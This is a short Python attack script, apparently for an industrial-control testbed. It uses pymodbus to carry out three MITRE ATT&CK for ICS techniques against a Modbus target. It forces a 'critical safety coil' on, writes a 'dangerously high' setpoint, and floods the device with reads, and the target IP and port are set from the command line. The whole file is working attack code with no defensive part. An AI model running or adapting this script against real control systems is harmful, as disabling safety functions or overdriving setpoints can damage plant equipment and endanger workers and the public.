from pymodbus.client import ModbusTcpClient
import time

class ICSAttacker:
    def __init__(self, target_ip="127.0.0.1", target_port=5020):
        self.target_ip = target_ip
        self.target_port = target_port
        self.client = ModbusTcpClient(self.target_ip, port=self.target_port)

    def connect(self):
        return self.client.connect()

    def run_technique(self, technique_id):
        """
        Implementations of MITRE ATT&CK for ICS techniques
        """
        if not self.connect():
            print("Failed to connect to target.")
            return

        if technique_id == "T0831": # Manipulation of Control
            print(f"Executing {technique_id}: Manipulation of Control...")
            # Force ON a critical safety coil
            self.client.write_coil(40001, True)
            
        elif technique_id == "T0856": # Parameter Modification
            print(f"Executing {technique_id}: Parameter Modification...")
            # Set high-level setpoint to dangerously high value
            self.client.write_register(40002, 9999)
            
        elif technique_id == "T0801": # Denial of Service
            print(f"Executing {technique_id}: Denial of Service (Flooding)...")
            for _ in range(100):
                self.client.read_coils(0, 1)
        
        self.client.close()

if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument("--technique", required=True, choices=["T0831", "T0856", "T0801"])
    parser.add_argument("--target", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=5020)
    args = parser.parse_args()

    attacker = ICSAttacker(args.target, args.port)
    attacker.run_technique(args.technique)
